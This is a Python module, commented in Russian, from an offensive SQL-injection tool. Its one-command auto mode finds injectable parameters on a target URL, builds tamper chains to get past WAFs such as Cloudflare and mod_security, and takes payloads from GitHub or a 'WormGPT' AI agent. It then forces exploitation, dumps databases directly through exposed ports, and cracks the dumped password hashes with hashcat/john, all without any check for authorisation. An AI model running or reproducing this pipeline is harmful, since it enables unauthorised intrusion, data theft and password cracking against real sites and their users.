"""
sqlo/core/auto.py — конвейер --auto (п.16 ТЗ: «для тупых»).

Вход: одна строка — URL, host или host:port.
Дальше всё само:
  1) resolve_target()   — ищем обходы/порты: HTTP-сервисы либо прямой DB-порт;
  2) probe_params()     — на живом URL находим параметризованные ручки
                          (из query/POST-шаблонов + типовые имена);
  3) detect+fuzz        — скармливаем цели штатному оркестратору
                          (scan_target: grammar/tamper/OOB/diff);
  4) CVE                — по баннеру версии подбираем CVE (sqlo.cve);
  5) tamper+payloads    — если есть API-ключи ИИ (worm_config.json /
                          WORMGPT_API_KEY) — генерируем через WormAgent;
                          если нет — берём внутренние наборы + открытые
                          репо GitHub (sqlo.payloads.github_sources);
  6) crack              — найденные хэши => hashcat/john (sqlo.crack).

Ничего не удаляется из ручного пути: auto — надстройка, вызывающая те же
функции, что и обычный CLI.
"""
from __future__ import annotations

import json
import sys
import os
import re
import time
from typing import Callable, Dict, List, Optional
from urllib.parse import urlparse, parse_qsl

from sqlo.core import compat
compat.ensure_path()


# ---------------------------------------------------------------------------
# Ключи ИИ: worm_config.json / окружение (как в оригинальном --worm)
# ---------------------------------------------------------------------------

def ai_keys_available() -> bool:
    """Есть ли хоть один рабочий ИИ-бэкенд (ключи в конфиге/окружении)."""
    if os.environ.get("WORMGPT_API_KEY", "").strip():
        return True
    try:
        import worm_backends                # type: ignore
        return bool(worm_backends.has_any_config())
    except Exception:
        pass
    # прямая проверка worm_config.json на случай отсутствия модуля
    for cand in ("worm_config.json",
                 os.path.join(compat.project_root(), "worm_config.json")):
        try:
            with open(cand, encoding="utf-8") as fp:
                cfg = json.load(fp)
            for b in cfg.get("backends", []):
                spec = cfg.get(b, {}) if isinstance(cfg.get(b), dict) else {}
                if str(spec.get("key", "")).strip() not in ("", "PUT-YOUR-KEY"):
                    return True
        except Exception:
            continue
    return False


# ---------------------------------------------------------------------------
# Подбор tamper/payload под цель: ИИ => иначе свои + GitHub
# ---------------------------------------------------------------------------

def _ai_payloads(dbms: str, waf_profile: str, log) -> Dict[str, list]:
    """Попытка сгенерировать стратегию WormAgent'ом. Ошибка => {}."""
    try:
        import sqli_orchestrator as so      # плоский модуль оригинала
        key = os.environ.get("WORMGPT_API_KEY", "")
        agent = so.WormAgent(api_key=key, verbose=False)
        recon = {"dbms": dbms, "waf": waf_profile,
                 "note": "auto mode strategy request"}
        strat = agent.generate_strategy(recon)
        payloads = [p for p in strat.get("payloads", []) if isinstance(p, str)]
        tampers = sorted(strat.get("tampers", {}).keys()) \
            if isinstance(strat.get("tampers"), dict) else []
        sqlmap_t = strat.get("sqlmap_tamper", "")
        log(f"[AUTO][AI] стратегия: {len(payloads)} payload, "
            f"tamper={sqlmap_t or ','.join(tampers) or '-'}")
        return {"payloads": payloads, "sqlmap_tamper": sqlmap_t}
    except Exception as e:
        log(f"[AUTO][AI] недоступен ({type(e).__name__}: {e}) — "
            f"беру внутренние + GitHub наборы")
        return {}


def build_attack_kit(dbms: str = "mysql", waf_profile: str = "",
                     use_ai: bool = True, use_github: bool = True,
                     log: Callable[[str], None] = print) -> Dict:
    """Сформировать набор атаки: payloads + tamper-цепочки (+sqlmap tamper).

    Приоритет источников (улучшение против оригинала — комбинирование,
    а не выбор одного):
      1. Внутренние реестры (sqlo.payloads / sqlo.tamper — лучшие образцы);
      2. GitHub открытые наборы (если включено; кэш ~/.sqlo);
      3. ИИ-генерация (если есть ключи) — поверх, как дельта.
    """
    from sqlo.payloads.advanced import all_payloads_for
    from sqlo.tamper.builtin import SQLMAP_TAMPER_MAP
    from sqlo.tamper.extra import TamperChain, EXTRA_TAMPERS
    from sqlo.tamper.builtin import BUILTIN_TAMPERS

    kit: Dict = {"dbms": dbms, "payloads": [], "tamper_names": [],
                 "sqlmap_tamper": SQLMAP_TAMPER_MAP.get(
                     dbms, "space2comment,randomcase"),
                 "sources": ["builtin"]}

    own = all_payloads_for(dbms)
    kit["payloads"].extend(own)

    if use_github:
        try:
            from sqlo.payloads.github_sources import github_payloads
            gh = github_payloads(auto_fetch=True, log=log)
            added = [p for p in gh if p not in kit["payloads"]]
            kit["payloads"].extend(added[:300])
            if added:
                kit["sources"].append(f"github(+{len(added[:300])})")
        except Exception as e:
            log(f"[AUTO][GH] пропуск: {e}")

    if use_ai and ai_keys_available():
        ai = _ai_payloads(dbms, waf_profile, log)
        if ai.get("payloads"):
            fresh = [p for p in ai["payloads"] if p not in kit["payloads"]]
            kit["payloads"][0:0] = fresh          # ИИ — в начало очереди
            kit["sources"].append(f"ai(+{len(fresh)})")
        if ai.get("sqlmap_tamper"):
            kit["sqlmap_tamper"] = ai["sqlmap_tamper"]

    # tamper-цепочки: профиль WAF => конкретные комбинации
    reg = {**BUILTIN_TAMPERS, **EXTRA_TAMPERS}
    chains: List[List[str]] = [["space2comment", "randomcase"],
                               ["between", "randomcase", "equaltolike"],
                               ["versionedkeywords", "space2morecomment"]]
    w = (waf_profile or "").lower()
    if "cloudflare" in w:
        chains.insert(0, ["space2comment", "nonrecursivereplacement",
                          "charencode"])
    elif mod := re.search(r"(mod_security|nginx|akamai|sucuri|incapsula)", w):
        chains.insert(0, ["randomcase", "apostophemask",
                          "nonrecursivereplacement"])
    live = [[n for n in c if n in reg] for c in chains]
    kit["chains"] = [TamperChain(c) for c in live if c]
    kit["tamper_names"] = sorted({n for c in live for n in c})

    # финальная дедупликация payload с сохранением приоритета источников
    kit["payloads"] = list(dict.fromkeys(kit["payloads"]))
    log(f"[AUTO] Kit: {len(kit['payloads'])} payload ({'+'.join(kit['sources'])}), "
        f"{len(kit['chains'])} tamper-цепочек, "
        f"sqlmap-tamper={kit['sqlmap_tamper']}")
    return kit


# ---------------------------------------------------------------------------
# Поиск параметризованных ручек на живом URL (для полностью «пустого» входа)
# ---------------------------------------------------------------------------

COMMON_PARAMS = ["id", "page", "user", "username", "q", "search", "cat",
                 "category", "item", "product_id", "pid", "lang", "file",
                 "url", "report", "year", "month", "sort", "order", "s",
                 "action", "email", "name", "ref", "token", "uid", "gid"]


def probe_params(base_url: str, max_probes: int = 12,
                 log=print) -> List[Dict]:
    """Для URL без query — подобрать живые параметры из COMMON_PARAMS:
    добавили param=1 => ответ изменился/не 404 => кандидат на инъекцию.

    Возвращает [{"url":..., "param":...}] — пустой список при неудаче.
    """
    try:
        from sqlo.core.http_client import HTTPClient
    except Exception as e:
        log(f"[AUTO] HTTPClient недоступен: {e}")
        return []
    parsed = urlparse(base_url)
    have = {k for k, _ in parse_qsl(parsed.query)}
    if have:                                   # параметры уже есть в URL
        return [{"url": base_url, "param": k} for k in sorted(have)]

    client = HTTPClient()
    try:
        base = client.request("GET", base_url)
        base_len = len(base.text) if base is not None else -1
    except Exception:
        base = None
        base_len = -1
    out: List[Dict] = []
    for p in COMMON_PARAMS[:max_probes]:
        sep = "&" if parsed.query else "?"
        url = f"{base_url}{sep}{p}=1"
        r = client.request("GET", url)
        if r is None:
            continue
        if r.status_code == 200 and abs(len(r.text) - base_len) > 32:
            out.append({"url": url, "param": p})
            log(f"[AUTO] Параметр '{p}' живёт (дельта тела "
                f"{abs(len(r.text) - base_len)} б) — кандидат")
        time.sleep(0.2)                        # вежливость к цели
    return out


# ---------------------------------------------------------------------------
# Главный вход: run_auto(target, args-like namespace)
# ---------------------------------------------------------------------------

def run_auto(target: str, args, log: Callable[[str], None] = print) -> int:
    """Полный автоцикл. Возвращает код выхода (0 — найдены уязвимости).

    args — argparse.Namespace основного оркестратора: сюда выставляются
    auto-флаги (--exploit/--html), дальше работа идёт штатным путём.
    """
    from sqlo.recon.ports import resolve_target

    t0 = time.time()
    log(f"[AUTO] Цель: {target}")

    # --- фаза 0 (п.6/п.7): комплект инструментов + анимация шприца --------
    # Пока идёт проверка тулзов, по ASCII-логотипу «вводится» шприц.
    # Анимация — только на TTY (иначе пачка escape-кодов в логах/pipe).
    try:
        from sqlo.tools.deps import check_all, CORE_TOOLS, missing
        _res = check_all(CORE_TOOLS)
        _absent = [s.name for s in missing(_res, core_only=False)]
        if sys.stdout.isatty():
            try:
                from sqlo.brand import animate_syringe
                animate_syringe(duration=2.5,
                                status="проверка инструментов"
                                       + (" (ставим: " + ",".join(_absent) + ")"
                                          if _absent else ""))
            except Exception:
                pass
        if _absent and getattr(args, "auto_install", True):
            from sqlo.tools.deps import install_missing
            log(f"[AUTO][TOOLS] Нет в PATH: {', '.join(_absent)} — ставим...")
            res_map = install_missing(_res, interactive=False,
                                      per_tool_cb=lambda n, ok:
                                      log(f"  {'OK' if ok else 'FAIL'}: {n}"))
            if not all(res_map.values()):
                log("[AUTO][TOOLS] Часть установок не удалась — фазы с этими "
                    "тулзами будут ограничены (sqlo --check-tools).")
        elif _absent:
            log("[AUTO][TOOLS] Нет в PATH: " + ", ".join(_absent))
    except Exception as e:
        log(f"[AUTO][TOOLS] чек комплекта пропущен: {e}")

    # --- фаза 1: порты/обходы --------------------------------------------
    info = resolve_target(target, timeout=getattr(args, "delay", 1.0) and 2.0,
                          log=log)
    urls = list(info["http_urls"])
    direct = list(info["db_endpoints"])

    # --- фаза 2: параметры -------------------------------------------------
    expanded: List[str] = []
    for u in urls:
        ps = probe_params(u, log=log)
        if ps:
            expanded.extend(p["url"] for p in ps[:4])
        else:
            expanded.append(u)
    targets = expanded or urls
    if not targets and direct:
        # прямого HTTP нет, но СУБД наружу торчит — дамп напрямую (own_sql)
        host = info["host"]
        port, dbms = direct[0]
        log(f"[AUTO] HTTP мёртв, но {dbms} доступен напрямую "
            f"({host}:{port}) — собственный движок дампа.")
        try:
            import own_sql                   # плоский модуль (корень проекта)
            rc = own_sql.direct_dump(host, port, dbms=dbms, log=log)
            return 0 if rc else 1
        except Exception as e:
            log(f"[AUTO] own_sql direct_dump: {e}")
            return 1
    if not targets:
        log("[AUTO] Ни HTTP, ни прямых DB-портов не найдено. "
            "Попробуй sqlo <ip> --auto --search-ports 1-1000 (nmap).")
        return 1
    log(f"[AUTO] Целей после разведки: {len(targets)}")

    # --- фаза 3: подготовка комплекта атаки (tamper/payload/CVE) ----------
    kit = build_attack_kit(dbms="mysql", use_ai=True, use_github=True,
                           log=log)
    try:                                    # сохраняем для оркестратора/GUI
        state_dir = os.path.join(os.path.expanduser("~"), ".sqlo")
        os.makedirs(state_dir, exist_ok=True)
        with open(os.path.join(state_dir, "last_auto_kit.json"),
                  "w", encoding="utf-8") as fp:
            json.dump({k: v for k, v in kit.items() if k != "chains"},
                      fp, ensure_ascii=False, indent=1)
    except OSError:
        pass

    # --- фаза 4: запуск штатного пайплайна на найденных целях -------------
    import sqli_orchestrator as so
    args.auto = True
    args.exploit = True                     # auto = сразу и эксплуатация
    args.html = True
    if getattr(args, "param", "") == "" and kit["payloads"]:
        pass                                # оркестратор сам фаззит все params
    rc = so.main_auto_targets(args, targets, log=log)

    # --- фаза 5: CVE по извлечённым баннерам ------------------------------
    try:
        from sqlo.cve.resolver import CVEResolver
        rv = CVEResolver()
        banners = []
        import glob as _glob
        rep_paths = ([os.path.join(os.getcwd(), "sqli_report.json")]
                     + sorted(_glob.glob("sqli_report_target_*.json")))
        for rp in rep_paths:
            if not os.path.isfile(rp):
                continue
            try:
                with open(rp, encoding="utf-8") as fp:
                    data = json.load(fp)
            except Exception:
                continue
            for r in (data if isinstance(data, list) else [data]):
                ev = " ".join(str(f.get("evidence", ""))
                              for f in r.get("findings", [])
                              if isinstance(f, dict))
                banners.append((r.get("target", ""), ev))
        for tgt, banner in banners:
            m = rv.match(kit["dbms"], banner)
            hits = [x for x in m.matches if x.get("applies")]
            if hits:
                log(f"[AUTO][CVE] {tgt}: применимо {len(hits)} CVE "
                    f"({', '.join(h['id'] for h in hits[:5])})")
    except Exception as e:
        log(f"[AUTO][CVE] разбор отчёта пропущен: {e}")

    # --- фаза 6 (п.15): «рассолка» дампа — CrackOrchestrator ---------------
    # Берём то, что легально скачал стенд (sqli_report*.json / exploit_data),
    # находим хэш-подобные колонки, снимаем unsalted lookup'ом, остальное —
    # hashcat/john (если поставлены в фазе 0) либо готовые команды.
    try:
        from sqlo.crack.orchestrator import CrackOrchestrator
        co = CrackOrchestrator(workdir="crack_work", run_tools=True)
        payload: Dict = {}
        import glob as _glob2
        rep_paths = ([os.path.join(os.getcwd(), "sqli_report.json")]
                     + sorted(_glob2.glob("sqli_report_target_*.json")))
        for rp in rep_paths:
            if not os.path.isfile(rp):
                continue
            try:
                with open(rp, encoding="utf-8") as fp:
                    data = json.load(fp)
            except Exception:
                continue
            rows = data if isinstance(data, list) else [data]
            for r in rows:
                ed = r.get("exploit_data") or {}
                if isinstance(ed, dict) and ed:
                    payload.update(ed)
                elif r.get("dumped_tables"):     # плоский формат одного отчёта
                    payload.setdefault("mysql", []).append(
                        {"tables": r["dumped_tables"]})
        if payload:
            summ = co.execute(payload)
            log(f"[AUTO][CRACK] хэшей: {summ['total_hashes']}, "
                f"распознано: {summ['identified']}, "
                f"вскрыто: {summ['cracked_total']} "
                f"(lookup {summ['cracked_lookup']} / "
                f"tools {summ['cracked_tools']})")
            if summ["pending_commands"]:
                log(f"[AUTO][CRACK] {len(summ['pending_commands'])} команд "
                    f"hashcat/john готовы -> {summ['summary_path']}")
        else:
            log("[AUTO][CRACK] дампа с хэш-колонками не найдено — фаза пропущена.")
    except Exception as e:
        log(f"[AUTO][CRACK] цикл рассолки пропущен: {e}")

    log(f"[AUTO] Готово за {time.time() - t0:.0f}s. Отчёт: sqli_report.html")
    return rc
